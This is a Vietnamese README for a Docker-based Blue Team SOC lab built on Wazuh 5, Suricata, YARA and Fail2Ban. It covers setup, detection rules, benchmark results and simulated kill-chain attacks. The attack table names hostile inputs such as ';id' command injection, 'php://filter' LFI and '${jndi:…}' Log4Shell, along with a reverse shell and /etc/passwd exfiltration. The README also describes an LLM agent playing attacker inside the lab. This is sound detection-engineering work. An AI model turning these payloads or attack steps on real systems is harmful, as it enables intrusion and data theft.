# mini-SOC – Blue Team lab bằng Docker

[English](README.md) | **Tiếng Việt**

Lab SOC thu nhỏ chạy hoàn toàn bằng **Docker Compose**: SIEM/XDR **Wazuh 5.0.0**, IDS **Suricata**,
**YARA**, **Fail2Ban**, **UFW**, máy chủ web **Debian 13** làm mục tiêu, máy **attacker** để mô phỏng
tấn công, cùng lớp tích hợp **VirusTotal / AlienVault OTX / LLM / Shuffle SOAR → Jira Service Management**.

Một lệnh để dựng, một lệnh để tấn công thử và kiểm tra Wazuh đã phát hiện:

```bash
./scripts/setup.sh && docker compose up -d --build   # dựng lab
./tests/run-e2e.sh                                   # tấn công giả lập + kiểm tra cảnh báo
```

> [!WARNING]
> **Chỉ dùng trong lab, không mở ra Internet.** Lab có máy nạn nhân cố ý yếu và các kịch bản tấn công giả lập.
> Mặc định mọi cổng chỉ nghe trên `127.0.0.1`, mật khẩu (kể cả tài khoản `victim`) được sinh ngẫu nhiên, và kịch bản
> tấn công từ chối chạy nếu mục tiêu nằm ngoài mạng lab `172.30.30.0/24`. Đừng đổi các mặc định này trên máy có IP công
> khai, và chỉ tấn công máy của chính bạn.

> **Giám sát server Ubuntu thật?** Dùng **chế độ production**: chỉ phần lõi Wazuh trên một máy quản lý riêng,
> agent + Fail2Ban + YARA (+ auditd) cài lên bao nhiêu server cũng được (LAN hoặc VPS), mặc định chỉ quan sát rồi mới chặn.
> Hướng dẫn tự triển khai từng bước: **[docs/production.vi.md](docs/production.vi.md)**.

---

## Mục lục

1. [Kiến trúc](#1-kiến-trúc)
2. [Mục đích và giới hạn](#2-mục-đích-và-giới-hạn)
3. [Cấu trúc thư mục](#3-cấu-trúc-thư-mục)
4. [Cài đặt nhanh](#4-cài-đặt-nhanh)
5. [Mô phỏng tấn công và kết quả kiểm thử](#5-mô-phỏng-tấn-công-và-kết-quả-kiểm-thử)
6. [Các thành phần hoạt động thế nào](#6-các-thành-phần-hoạt-động-thế-nào)
7. [Tích hợp: VirusTotal, OTX, LLM, Telegram/email, Shuffle → Jira](#7-tích-hợp-virustotal-otx-llm-telegramemail-shuffle--jira)
8. [Kết nối Windows 11 + Sysmon](#8-kết-nối-windows-11--sysmon)
9. [Biến môi trường](#9-biến-môi-trường)
10. [Vận hành hằng ngày](#10-vận-hành-hằng-ngày)
11. [Xử lý sự cố](#11-xử-lý-sự-cố)
12. [Tài liệu tham khảo](#12-tài-liệu-tham-khảo)
- [Chế độ production: giám sát server Ubuntu thật](docs/production.vi.md) (tài liệu riêng)

---

## 1. Kiến trúc

```mermaid
flowchart LR
    subgraph HOST["Máy chủ Docker (Linux)"]
        direction LR
        subgraph LAB["lab-net · 172.30.30.0/24 (chỉ attacker ↔ endpoint)"]
            direction TB
            ATT["🕵️ attacker<br/>172.30.30.100<br/>nmap · hydra · nikto · sqlmap"]

            subgraph DEB["debian13 · agent-net .20 + lab-net .20"]
                direction TB
                APACHE["Apache :80"]
                SSH["OpenSSH :22"]
                UFW["UFW"]
                F2B["Fail2Ban"]
                YARA["YARA watcher"]
                AGENT["Wazuh agent 5.0.0"]
                SURI["Suricata IDS<br/>(cùng netns, nghe mọi card)"]
            end
        end

        subgraph BACK["soc-net backend · 172.30.10.0/24 (lõi SIEM, tách khỏi endpoint)"]
            direction TB
            subgraph WAZUH["SIEM / XDR · Wazuh 5.0.0"]
                direction TB
                MGR["wazuh.manager<br/>soc-net .10 · agent-net .10<br/>:1517 agent · :55000 API"]
                IDX["wazuh.indexer<br/>172.30.10.11<br/>rule Sigma · detector · finding"]
                DASH["wazuh.dashboard<br/>172.30.10.12 · :443"]
            end

            ENR["soc-enricher<br/>172.30.10.40"]
            SHUF["Shuffle SOAR (tuỳ chọn)<br/>172.30.10.50-53 · :3001"]
        end
    end

    WIN["🪟 Windows 11 VM<br/>Sysmon + Wazuh agent<br/>(DHCP trong mạng của bạn)"]
    ANALYST["👤 Analyst"]
    VT["VirusTotal"]
    OTX["AlienVault OTX"]
    LLM["LLM API"]
    JIRA["Jira Service Management"]

    ATT -- "scan / brute force / web attack / thả mã độc" --> DEB
    AGENT -- "log + telemetry (agent-net, HTTPS :1517)" --> MGR
    WIN -- "log + telemetry (HTTPS :1517 qua IP host)" --> MGR
    MGR --> IDX --> DASH
    IDX -- "finding" --> ENR
    ENR -- "hash" --> VT
    ENR -- "IP" --> OTX
    ENR -- "tóm tắt" --> LLM
    ENR -- "webhook" --> SHUF
    SHUF -- "Basic auth / API" --> JIRA
    ENR -. "hoặc tạo ticket trực tiếp" .-> JIRA
    ANALYST -- "HTTPS :443" --> DASH
    ANALYST -- "SSH :2222" --> DEB
```

| Thành phần | Container | IP (mặc định) | Cổng publish ra host | Vai trò |
|---|---|---|---|---|
| Wazuh manager | `wazuh.manager` | soc-net .10 + agent-net .10 | 1514, 1517, 55000 | Nhận log từ agent, Engine decode/chuẩn hoá sự kiện, Server API |
| Wazuh indexer | `wazuh.indexer` | 172.30.10.11 | – | Lưu sự kiện, chạy rule Sigma (Ruleset Management), sinh *finding* |
| Wazuh dashboard | `wazuh.dashboard` | 172.30.10.12 | 443 | Giao diện cho analyst |
| Máy nạn nhân Debian 13 | `debian13` | agent-net .20 + lab-net .20 | 8080→80, 2222→22 | Apache, SSH, UFW, Fail2Ban, YARA, Wazuh agent |
| Suricata IDS | `suricata` | dùng chung IP của `debian13` | – | Nghe trực tiếp card mạng của `debian13`, ghi `eve.json` |
| soc-enricher | `soc-enricher` | 172.30.10.40 | – | Làm giàu finding (VT/OTX/LLM) và chuyển tới Shuffle/Jira |
| Attacker | `attacker` | lab-net .100 | – | Công cụ tấn công giả lập |
| Shuffle (tuỳ chọn) | `shuffle-*` | 172.30.10.50–53 | 3001, 3443 | SOAR: workflow webhook → Jira |
| Windows 11 | VM bên ngoài | IP trong mạng của bạn | – | Sysmon + Wazuh agent, kết nối tới IP của máy chạy Docker |

Lab dùng ba mạng Docker tách biệt để endpoint bị tấn công không chạm được lõi SIEM:
`soc-net` (backend: indexer, manager, dashboard, soc-enricher), `agent-net` (manager ↔ debian13, chỉ cổng agent),
và `lab-net` (attacker ↔ debian13). `debian13` nằm trên `agent-net` + `lab-net`; attacker chỉ ở `lab-net` nên
chạm được máy nạn nhân chứ không chạm tới indexer, dashboard hay API. Đổi dải mạng bằng `SOC_NET_PREFIX`,
`SOC_AGENT_NET_PREFIX` và `SOC_LAB_NET_PREFIX` trong `.env` (ví dụ khi trùng mạng có sẵn).

Hai service chạy một lần rồi thoát lúc khởi động: `wazuh.content-init` (bật integration Suricata/iptables và nạp
rule tuỳ chỉnh vào Wazuh 5) và `wazuh.enroll` (tạo enrollment token để `debian13` tự đăng ký agent).

---

## 2. Mục đích và giới hạn

Lab Blue Team thu nhỏ để **học, viết và thử rule phát hiện, thử luồng phản ứng (Shuffle → Jira), demo**.
Bản lab không dùng để giám sát hệ thống thật; để giám sát server Ubuntu thật, dùng
[chế độ production](docs/production.vi.md) (cấu hình và mặc định khác hẳn lab).

**Trước khi chạy**
- **Phần cứng:** riêng Wazuh single-node cần tối thiểu 4 CPU, 8 GB RAM, 50 GB đĩa; Shuffle cần thêm ≥ 4 GB RAM. Nên có ≥ 16 GB RAM, ≥ 100 GB SSD.
  Khi kiểm thử lab này (indexer heap 2 GB, chưa bật Shuffle), toàn bộ container dùng khoảng **4,5 GB RAM** (indexer ~3,2 GB, manager ~0,8 GB, dashboard ~0,3 GB); image chiếm khoảng **7,5 GB** đĩa, Shuffle thêm ~3,2 GB. Heap indexer dưới 2 GB làm Wazuh 5 lỗi khi tải bộ IOC (khi bật integration IOC). **Chỉ có một VPS 2-4 GB?** Dùng [chế độ nhẹ](docs/production.vi.md#chế-độ-nhẹ-cho-một-vps-2-4-gb-ram): heap 512m, không dashboard, tổng ~1,9 GB (không mất phát hiện nào, chỉ mất giao diện web).
- **Kernel:** đặt `vm.max_map_count` ≥ 262144 trên host, nếu không Wazuh indexer sẽ không chạy đúng (`scripts/setup.sh` tự làm việc này):
  ```bash
  sudo sysctl -w vm.max_map_count=262144
  echo 'vm.max_map_count=262144' | sudo tee /etc/sysctl.d/99-wazuh.conf
  ```

**Giới hạn**
- **Windows 11 + Sysmon không chạy trong Docker** trên host Linux; dùng VM hoặc máy thật và kết nối agent tới manager (mục 8).
- **Suricata chạy ở chế độ IDS.** IPS inline cần NFQUEUE hoặc AF_PACKET với hai card mạng, nên đặt trên VM riêng nếu muốn thử.
- **Container dùng chung kernel với host**, nên kết quả giám sát mức kernel và hành vi của UFW/Fail2Ban khác máy thật.
- **Wazuh 5.0** thay đổi nhiều so với 4.x: rule/decoder và script active response viết cho 4.x không dùng nguyên được; tutorial cũ cần đối chiếu tài liệu 5.x (xem mục 6.1).
- **Một node, không HA, không sao lưu.** `docker compose down -v` xoá toàn bộ dữ liệu.
- **Chưa hardening:** chứng chỉ tự ký, mật khẩu sinh tự động nằm trong `config/`, secret trong `.env` (kể cả `VICTIM_PASSWORD` của tài khoản `victim`, sinh ngẫu nhiên). Máy nạn nhân cố ý có lỗ hổng (thư mục upload ghi được, SSH bằng mật khẩu). Không commit `.env`/`config/`, không mở cổng ra Internet: cổng lab mặc định chỉ nghe trên `127.0.0.1` (biến `LAB_BIND_ADDRESS`, `AGENT_BIND_ADDRESS`, `API_BIND_ADDRESS`).
- **Dịch vụ ngoài:** VirusTotal Public API giới hạn 500 request/ngày, 4 request/phút và cấm dùng thương mại. LLM enrich gửi nội dung cảnh báo ra nhà cung cấp LLM, nên không dùng với log thật chứa dữ liệu nhạy cảm (có thể dùng LLM chạy cục bộ như Ollama).

**Sử dụng hợp pháp:** chỉ chạy công cụ tấn công giả lập vào máy và mạng của chính bạn hoặc được cho phép bằng văn bản. Dùng file thử EICAR thay cho mã độc thật.

---

## 3. Cấu trúc thư mục

```text
.
├── docker-compose.yml              # Toàn bộ lab
├── docker-compose.prod.yml         # Chế độ production: chỉ lõi Wazuh cho máy quản lý
├── .env.example                    # Biến môi trường mẫu (copy thành .env)
├── .env.prod.example               # Biến môi trường mẫu cho production (copy thành .env.prod)
├── scripts/
│   ├── setup.sh                    # Chuẩn bị lần đầu: .env, vm.max_map_count, chứng chỉ, mật khẩu
│   ├── gen-certs.sh                # Sinh CA + chứng chỉ TLS + mật khẩu (chạy trong container)
│   ├── mint-token.sh               # Tạo enrollment token cho agent bên ngoài (Windows 11, server thật)
│   └── prod/                       # Production: setup-manager, manager-firewall, deploy-agents,
│                                   #   check-agents, backup, restore
├── agent/ubuntu/                   # Cài agent + Fail2Ban + YARA (+ auditd) lên server Ubuntu thật,
│                                   #   selftest, gỡ cài đặt, tạo bundle cho server không có Internet
├── wazuh/
│   ├── content/
│   │   ├── content-init.py         # Bật integration chuẩn + nạp decoder/rule tuỳ chỉnh vào Wazuh 5
│   │   └── mini-soc.json           # Decoder + rule Sigma cho YARA và Fail2Ban
│   └── enroll/mint-token.sh        # Token đăng ký cho agent debian13
├── endpoints/
│   ├── debian13/                   # Máy nạn nhân: Dockerfile, cấu hình Apache/SSH/Fail2Ban/UFW/YARA, ossec.conf
│   ├── attacker/                   # Máy tấn công + kịch bản attacks/01..04
│   └── windows11/                  # install-agent.ps1, simulate-attacks.ps1
├── suricata/                       # start.sh + rules/local.rules
├── yara/rules.yar                  # Rule YARA (mount vào debian13)
├── integrations/soc-enricher/      # enricher.py: VT / OTX / LLM → Shuffle / Jira
├── soar/docker-compose.shuffle.yml # Shuffle SOAR (tuỳ chọn)
├── benchmark/                      # Benchmark ATT&CK: bench.py, compare.py, techniques/, holdout/, benign/
├── tests/
│   ├── run-e2e.sh                  # Kiểm thử end-to-end
│   ├── docker-compose.mock.yml     # Mock VT/OTX/LLM/Shuffle/Jira để thử tích hợp không cần key
│   └── mock-services/mock.py
└── docs/
    ├── production.vi.md            # Hướng dẫn chế độ production (production.md: tiếng Anh)
    └── images/                     # Ảnh chụp kết quả
```

---

## 4. Cài đặt nhanh

Yêu cầu: Linux (hoặc WSL2), Docker Engine ≥ 24 và Docker Compose v2, `sudo` để đặt `vm.max_map_count`.

```bash
git clone https://github.com/joshungpv/Security-Operations-Center.git
cd Security-Operations-Center

# 1) Chuẩn bị: tạo .env (kèm mật khẩu ngẫu nhiên cho tài khoản victim), chứng chỉ TLS và mật khẩu trong config/
#    (nếu có Windows agent, đặt WAZUH_MANAGER_PUBLIC_ADDRESS trong .env = IP máy này TRƯỚC khi chạy)
./scripts/setup.sh

# 2) Dựng lab (lần đầu tải ~7,5 GB image và build 2 image, mất vài phút)
docker compose up -d --build

# 3) Theo dõi đến khi mọi service healthy (khoảng 3–4 phút)
docker compose ps
```

Sau khi `debian13` healthy, chờ thêm khoảng 1–2 phút để manager nạp rule tuỳ chỉnh (YARA, Fail2Ban) từ indexer
(log manager có dòng `Successfully synchronized space 'custom'`). `tests/run-e2e.sh` tự chờ bước này.

Mở **https://localhost** trên chính máy chạy Docker, chấp nhận chứng chỉ tự ký, đăng nhập. Cổng chỉ nghe trên
`127.0.0.1`; muốn mở từ máy khác trong LAN thì đặt `LAB_BIND_ADDRESS=<IP LAN của host>` trong `.env` (đừng dùng
`0.0.0.0` trên máy có IP công khai), hoặc dùng SSH tunnel `ssh -L 8443:127.0.0.1:443 <host>`.

- User: `admin`
- Mật khẩu: `grep '^WAZUH_INDEXER_ADMIN_PASSWORD=' config/credentials/indexer.env | cut -d= -f2-`

Kiểm tra agent đã kết nối:

```bash
docker compose logs enroll content-init      # token + nội dung phát hiện đã nạp
docker compose exec debian13 /var/ossec/bin/wazuh-control status
```

Bật thêm Shuffle SOAR:

```bash
docker compose -f docker-compose.yml -f soar/docker-compose.shuffle.yml up -d
# giao diện: http://localhost:3001
```

---

## 5. Mô phỏng tấn công và kết quả kiểm thử

Kịch bản trong `endpoints/attacker/attacks/` đi theo kill chain:

| Bước | Script | Hành động | Phòng thủ phản ứng |
|---|---|---|---|
| 1 | `01-recon.sh` | `nmap -sS` + `-sV --script http-title` | Suricata: *Nmap SYN scan*, *port scan*; Sigma apache: *Nmap Scripting Engine UA* |
| 2 | `02-web-scan.sh` | Payload SQLi, path traversal, webshell probe, UA sqlmap, Nikto 60 s | Sigma apache: *SQL injection*, *Path traversal*, *recon tool UA*; Fail2Ban `apache-badbots` |
| 3 | `03-malware-drop.sh` | SSH bằng mật khẩu bị lộ, thả EICAR, webshell PHP, reverse shell script | YARA phát hiện + **tự cách ly** vào `/var/quarantine`; Wazuh FIM; VirusTotal tra hash |
| 4 | `04-ssh-bruteforce.sh` | Hydra brute force SSH | Log SSH thất bại → Wazuh; **Fail2Ban ban IP** attacker bằng iptables; Suricata *SSH connection burst* |
| 5 | `05-persistence.sh` | Thêm khóa SSH của attacker vào `~/.ssh/authorized_keys` + thả script `/tmp` | FIM mức `high` *authorized_keys bị thêm/sửa* (T1098.004) |
| 6 | `06-reverse-shell.sh` | Reverse shell `bash` fileless gọi về attacker | Watcher reverse shell `critical` (T1059); Suricata *C2 ra cổng nghi ngờ* |
| 7 | `07-exfiltration.sh` | Gửi `/etc/passwd` ra ngoài qua HTTP + kết nối cổng C2 | Suricata egress *EXFIL /etc/passwd* + *C2 port* (T1048) |
| 8 | `08-privesc.sh` | Thử sudo, liệt kê SUID, thử sửa `/etc/passwd` | Bị chặn (victim không có sudo / không ghi được `/etc`); là kiểm chứng ngược |
| 9 | `09-web-exploits.sh` | Command injection (`;id`), LFI / PHP wrapper (`php://filter`), Log4Shell (`${jndi:…}`), path traversal mã hoá kép | Suricata *WEB Command injection / LFI / Log4Shell / Path traversal (mã hoá)* (T1190, T1059) |

Lưu ý: `04-ssh-bruteforce.sh` chạy **cuối** trong `run-all.sh`, vì nếu không Fail2Ban sẽ ban IP và chặn các bước 5–8 (đều cần SSH). `run-e2e.sh` còn kiểm tra phân mảnh mạng (attacker không chạm được lõi Wazuh) và báo việc bắt tiến trình reverse shell fileless ở mức thông tin — nó phụ thuộc chu kỳ quét 10 giây có trùng với shell sống ngắn hay không, trong khi kết nối C2 ra ngoài của shell thì luôn bị bắt.

Chạy từng bước hoặc tất cả:

```bash
docker compose exec attacker bash /opt/attacks/01-recon.sh
docker compose exec attacker bash /opt/attacks/run-all.sh
```

Kịch bản chỉ chạy được trong lab: `common.sh` từ chối mọi mục tiêu (`TARGET`) không phân giải ra IP thuộc
`SOC_LAB_NET_PREFIX` (mặc định `172.30.30.0/24`), và các bước SSH lấy mật khẩu `victim` từ `VICTIM_PASSWORD` trong `.env`.
`benchmark/bench.py` kiểm tra tương tự trước khi chạy.

Hoặc dùng script kiểm thử tự động (chạy toàn bộ kịch bản, chờ detector, đếm finding):

```bash
./tests/run-e2e.sh
# thử luôn lớp tích hợp bằng dịch vụ giả lập (không cần API key thật):
docker compose -f docker-compose.yml -f tests/docker-compose.mock.yml up -d
COMPOSE="docker compose -f docker-compose.yml -f tests/docker-compose.mock.yml" ./tests/run-e2e.sh
```

### Kết quả đã chạy thực tế

Chạy ngày 29/12/2026 trên máy 4 vCPU, 16 GB RAM, Docker 29.10 + Compose v5.8, **dựng mới hoàn toàn**
(`docker compose down -v`, `setup.sh`, `up -d --build`, rồi `tests/run-e2e.sh` kèm mock tích hợp). Lab sẵn sàng sau khoảng
3 phút 45 giây; cả 9 kiểm tra đều đạt:

| Kết quả | Số finding | Kiểm tra |
|---|---|---|
| PASS | 1 | Apache/Sigma: SQL injection |
| PASS | 107 | Apache/Sigma: user-agent công cụ tấn công (Nikto, sqlmap, Nmap NSE) |
| PASS | 1 | FIM: file mới trong web root |
| PASS | 1 | Fail2Ban: ban IP attacker (rule tuỳ chỉnh; rule chuẩn *Fail2Ban banned an address* cũng bắn) |
| PASS | 12 | SSH: đăng nhập thất bại |
| PASS | 2 | Suricata: brute force SSH |
| PASS | 2 | Suricata: quét cổng Nmap |
| PASS | 3 | YARA: file độc hại (EICAR, reverse shell...) đã bị cách ly |
| PASS | 1 | YARA: webshell PHP (critical) |

Cùng lúc, `soc-enricher` (chạy với `tests/docker-compose.mock.yml`) đã gọi VirusTotal cho hash của file YARA, OTX cho IP
attacker, LLM để tóm tắt, rồi gửi webhook Shuffle và tạo ticket Jira cho từng cảnh báo `high`/`critical`.

**Phạm vi đã kiểm thử và chưa kiểm thử**

- Toàn bộ luồng trên chạy thật trong Docker; riêng lớp tích hợp được thử bằng **dịch vụ giả lập** (`tests/mock-services`)
  vì không dùng API key thật. Với key thật, chỉ cần điền `.env`.
- Shuffle: đã dựng và mở được giao diện; workflow Webhook → Jira **chưa chạy thật** vì cần Internet để tải app Jira và
  một site Jira thật.
- Windows 11 + Sysmon: script `endpoints/windows11/*.ps1` chưa chạy trên máy Windows thật trong lần kiểm thử này.
- Môi trường kiểm thử không truy cập được mirror Debian, nên ảnh `debian13` được build với
  `TARGET_BASE_IMAGE=ubuntu:26.04` (cùng Dockerfile, cùng tên gói). Mặc định của repo vẫn là `debian:13`.
- Môi trường kiểm thử giới hạn `nofile=20000` và không cho `memlock`, nên indexer chạy kèm một file override riêng
  (`discovery.type=single-node`, tắt memory lock). Trên máy của bạn, compose mặc định dùng đúng cấu hình của wazuh-docker.

### Benchmark: đo khả năng phát hiện theo MITRE ATT&CK

`tests/run-e2e.sh` kiểm tra lab chạy đúng. `benchmark/` đo lab phát hiện **tốt tới đâu**, bằng số liệu, để so các
kiến trúc (và các bản fork của repo) trên cùng một thước đo: 28 kỹ thuật ATT&CK trên Linux thuộc 12 chiến thuật,
4 thao tác bình thường để đếm báo nhầm, mỗi lượt đo ra một file JSON, có script so sánh.

```bash
python3 benchmark/bench.py --label baseline --fresh     # ~40 phút, kết quả ở benchmark/results/
python3 benchmark/compare.py benchmark/reference/main-75670c4.json benchmark/results/baseline-*.json
```

Kết quả tham chiếu (29/12/2026, 4 vCPU / 16 GB, file ở `benchmark/reference/`). Cột bên phải là main có FIM
theo dõi tức thời cả `/etc` và giám sát dòng lệnh (snoopy, mục 6.7).

| Chỉ số | main `75670c4` | Có FIM `/etc` + giám sát dòng lệnh |
|---|---|---|
| Bắt được ở bộ chính (28 kỹ thuật) | 17 (61%) | 26 (93%) |
| Bắt được ở mức medium trở lên | 54% | 89% |
| Finding mang đúng mã ATT&CK | 29% | 68% |
| Bắt được ở bộ né (`holdout/`, 12) | 4 (33%) | 7 (58%) |
| Báo nhầm khi chỉ có hoạt động bình thường (medium+ / tổng) | 2 / 13 | 2 / 13 |
| Cảnh báo do chính hệ thống giám sát tự sinh | 56 | 0 |
| Sự kiện vào indexer mỗi lượt | 1.743 | khoảng 4.300 |
| RAM đỉnh cả lab | 5,3 GB | 5,3–5,8 GB (dao động giữa các lượt) |

Chi tiết chỉ số và quy trình cho bản fork: [benchmark/README.vi.md](benchmark/README.vi.md).

**AI agent tấn công trong lab cô lập:** [`benchmark/ai_attacker.py`](benchmark/ai_attacker.py) cho một agent (Claude,
hoặc playbook cố định khi không có API key) đóng vai kẻ tấn công: mỗi vòng nó nhìn kết quả bước trước rồi tự chọn
bước tiếp theo trong thực đơn kỹ thuật có sẵn của lab. **An toàn:** container attacker chỉ ở mạng lab, không ra
Internet, mọi lệnh vẫn qua rào chắn mục tiêu lab; "bộ não" (gọi LLM) chạy ở máy chủ, API key không bao giờ vào
container attacker; agent chỉ chọn trong menu cố định, không tự sinh mã tấn công mới.

```bash
python3 benchmark/ai_attacker.py --scripted --response enforce     # playbook cố định, không cần API key
AI_ATTACKER_MODEL=claude-haiku-5-5 python3 benchmark/ai_attacker.py --response enforce   # để Claude tự lái
```

Một lượt tham chiếu (playbook cố định, responder `enforce`, `benchmark/reference/ai-attacker-enforce.json`):

| Chỉ số | Kết quả |
|---|---|
| Bước agent chạy | 9 (trinh sát → web → thả mã độc → bền bỉ → reverse shell → rút dữ liệu → leo thang → dò SSH) |
| Phát hiện (có finding trong cửa sổ thời gian của bước) | 9/9 (100%) |
| Finding gắn đúng mã ATT&CK | 6/9 (67%) — vài rule Suricata không gắn mã nên thấp hơn |
| Thời gian ngăn chặn (chặn IP + khoá phiên sau reverse shell) | 7,1s |

Để Claude tự lái, điền `ANTHROPIC_API_KEY` vào `.env`; chưa thử với LLM thật trong lần dựng này.

**Bản production trên Ubuntu thật (có auditd):** [benchmark/prod/](benchmark/prod/README.vi.md) đo 32 kỹ thuật tại chỗ trên
một máy thử: 27/32 phát hiện, 75% ở mức medium trở lên (kernel thật, auditd thật; máy thử không có systemd, xem lưu ý trong đó).

### Ảnh chụp

**Tổng quan Wazuh 5 sau khi chạy kịch bản** – 1 agent active, finding theo mức độ, MITRE ATT&CK:

![Wazuh overview](docs/images/01-overview.png)

**Finding của YARA, Fail2Ban (rule tuỳ chỉnh) và Suricata**, có tactic/technique MITRE:

![Findings YARA Suricata Fail2Ban](docs/images/02-findings-yara-suricata-fail2ban.png)

**Toàn bộ finding (MITRE ATT&CK → Findings)**:

![MITRE findings](docs/images/03-mitre-findings.png)

**Kết quả `tests/run-e2e.sh`**:

![E2E result](docs/images/04-e2e-result.png)

---

## 6. Các thành phần hoạt động thế nào

### 6.1 Wazuh 5.0.0 – khác gì so với 4.x

Lab dùng image chính thức `wazuh/wazuh-manager|indexer|dashboard:5.0.0`. Những điểm mới ảnh hưởng tới cấu hình:

- **Agent đăng ký bằng enrollment token** qua cổng **1517/HTTPS** (không còn đăng ký bằng mật khẩu qua 1515).
  Service `enroll` gọi `POST /agents/enrollment-tokens` của Server API rồi đưa token cho `debian13`.
- **Rule là Sigma**, nằm trong **Content Manager** của wazuh-indexer, chia theo *space*: `standard` (từ Wazuh CTI,
  chỉ đọc) và `draft → test → custom` (nội dung của bạn). Không còn `local_rules.xml`/`local_decoder.xml`.
- **Phát hiện chạy trên indexer**: mỗi integration có một *detector* chạy 1–2 phút/lần trên `wazuh-events-v5-*` và ghi
  **finding** vào `wazuh-findings-v5-*` (có `wazuh.rule.title`, `level`, MITRE ATT&CK). Vì vậy cảnh báo xuất hiện chậm
  hơn sự kiện khoảng 1–2 phút.
- Một số integration có sẵn **bị tắt mặc định** (Suricata, iptables...). `content-init` bật chúng qua
  `PUT /_plugins/_content_manager/integrations/{id}` và kiểm tra lại bằng logtest.
- Indexer có sẵn snapshot ruleset nên chạy được cả khi không có Internet; có Internet thì tự cập nhật từ Wazuh CTI.

Nội dung tuỳ chỉnh của lab nằm trong `wazuh/content/mini-soc.json`:

| Loại | Tên | Ý nghĩa |
|---|---|---|
| Integration | `mini-soc` (category `security`) | Nhóm decoder + rule của lab |
| Decoder | `decoder/mini-soc-json/0` | Root: chỉ nhận `/var/log/yara/*.json`, `/var/log/fail2ban/*.json`, parse JSON |
| Decoder | `decoder/mini-soc-yara/0` | Map kết quả YARA sang trường chuẩn (`file.*`, `rule.name`, `event.*`) |
| Decoder | `decoder/mini-soc-fail2ban/0` | Map sự kiện ban/unban (`source.ip`, `rule.name` = jail) |
| Rule | YARA – file độc hại bị phát hiện và cách ly | `high`, MITRE T1105 |
| Rule | YARA – webshell PHP trên web server | `critical`, MITRE T1505.003 |
| Rule | Fail2Ban – IP bị chặn do brute force | `high`, MITRE T1110 |
| Rule | Reverse shell – tiến trình kết nối ngược ra ngoài | `critical`, MITRE T1059 |

Sửa file JSON rồi chạy lại: `docker compose up content-init` (script idempotent; muốn nạp lại từ đầu thì xoá
integration trong *Ruleset* của dashboard hoặc `DELETE /_plugins/_content_manager/space/draft`). Rule tuỳ chỉnh được
gắn vào detector `mini-soc-custom`.

**Rule FIM mức cao (`wazuh/content/mini-soc-fim.json`).** Cảnh báo FIM chuẩn khi file mới/đổi chỉ ở mức `low`, quá
nhẹ cho một hành vi cài cắm duy trì. Detector `wazuh-fim` chuẩn không cho gắn custom rule, nên `content-init` tạo một
integration `wazuh-fim` riêng và detector **`mini-soc-fim`** (đọc `wazuh-events-v5-system-activity`) cho các rule FIM
mức cao hơn:

| Loại | Tên | Ý nghĩa |
|---|---|---|
| Rule | Persistence – khóa SSH authorized_keys bị thêm/sửa | `high`, MITRE T1098.004 |
| Rule | Persistence – sửa file khởi động shell/cron/dịch vụ | `high`, MITRE T1546.004 / T1053.003 |
| Rule | Privilege escalation – cấu hình sudo bị sửa | `high`, MITRE T1548.003 |
| Rule | Persistence – tài khoản/nhóm hệ thống thay đổi (`/etc/passwd`, `shadow`, `group`, `gshadow`) | `medium`, MITRE T1136.001 |
| Rule | Defense evasion – cấu hình tường lửa UFW thay đổi | `high`, MITRE T1562.004 |
| Rule | Defense evasion – ld.so.preload bị tạo hoặc sửa | `critical`, MITRE T1574.006 |

Khi `~/.ssh/authorized_keys` thay đổi, sẽ sinh finding mức `high` (và được `soc-enricher` đẩy sang Jira) bên cạnh
finding `low` "File created" chuẩn. Rule thứ hai làm điều tương tự cho các chỗ cài cắm phổ biến: file khởi động shell
(`~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.zshrc`…), `/etc/profile*`, cron (`/etc/cron*`), `/etc/rc.local` và
đường dẫn unit systemd. Nó vá lỗ hổng: trước đây sửa `~/.bashrc` chỉ sinh finding `medium` "File modified". FIM realtime
trên `/home`, `/root`, toàn bộ `/etc` và `/var/spool/cron` làm các rule này bắn trong vài giây. `/etc` được theo dõi cả
thư mục là có chủ ý: theo dõi từng file như `/etc/passwd` hay `/etc/crontab` mất tác dụng sau lần đầu file bị thay bằng
file mới, điều mà `useradd`, `sed -i` và hầu hết trình soạn thảo đều làm (bộ né của benchmark cho thấy điều này).
Thêm rule cho đường dẫn nhạy cảm khác vào cùng file này.

Thử một dòng log với rule bằng logtest:

```bash
PASS=$(grep ADMIN config/credentials/indexer.env | cut -d= -f2-)
docker compose exec wazuh.indexer curl -sk -u "admin:$PASS" -H 'Content-Type: application/json' \
  -X POST https://localhost:9200/_plugins/_content_manager/logtest/normalization -d '{
  "space":"custom","queue":49,"location":"/var/log/yara/yara.json",
  "event":"{\"program\":\"yara\",\"host\":\"debian13\",\"yara\":{\"rules\":\"EICAR_Test_File\",\"file\":\"/tmp/x\",\"sha256\":\"abc\",\"md5\":\"def\",\"size\":68,\"action\":\"quarantined\"}}"}'
```

### 6.2 Máy nạn nhân `debian13`

- Image build từ `debian:13`; Wazuh agent 5.0.0 được **copy từ image chính thức `wazuh/wazuh-agent:5.0.0`**
  nên không cần repo apt của Wazuh lúc build.
- Dịch vụ: Apache (`/var/www/html`, thư mục upload `uploads/` cố ý để ghi được), OpenSSH (tài khoản `victim` đăng nhập
  bằng mật khẩu để mô phỏng; mật khẩu lấy từ `VICTIM_PASSWORD`, không cố định trong image), rsyslog, UFW (deny incoming, chỉ mở 22/80), Fail2Ban, YARA watcher.
- Agent thu thập: `auth.log`, log Apache, `fail2ban.log` + `fail2ban/fail2ban.json`, `suricata/eve.json`, `yara/yara.json`,
  FIM thời gian thực trên `/var/www/html`, toàn bộ `/etc` (cron, systemd, sudoers, tài khoản, tường lửa), `/var/spool/cron`,
  `/home`, `/root` (bắt cài cắm qua SSH `authorized_keys`) và `/tmp`, `/var/tmp`, `/dev/shm` (payload bị thả; bỏ qua file tạm
  `/tmp/hc_*` của chính Wazuh agent, vốn sinh 56–153 finding giả mỗi lượt đo); mọi lệnh được thực thi (execmon, xem 6.7); syscollector, SCA, rootcheck.
  Cấu hình ở `endpoints/debian13/wazuh/ossec.conf`.
- `endpoints/debian13/rootfs/` chứa cấu hình được copy vào image (Fail2Ban jail + action `wazuh-json`, YARA watcher, entrypoint).

### 6.3 Suricata

- Container `suricata` dùng `network_mode: service:debian13` nên thấy đúng lưu lượng vào/ra máy nạn nhân (giống Suricata cài
  trên host). Chạy IDS AF_PACKET và mặc định nghe trên **mọi** card mạng của endpoint (debian13 ở `agent-net` + `lab-net`),
  nên bắt được lưu lượng tấn công dù vào card nào; ép một card bằng `SURICATA_IFACE`.
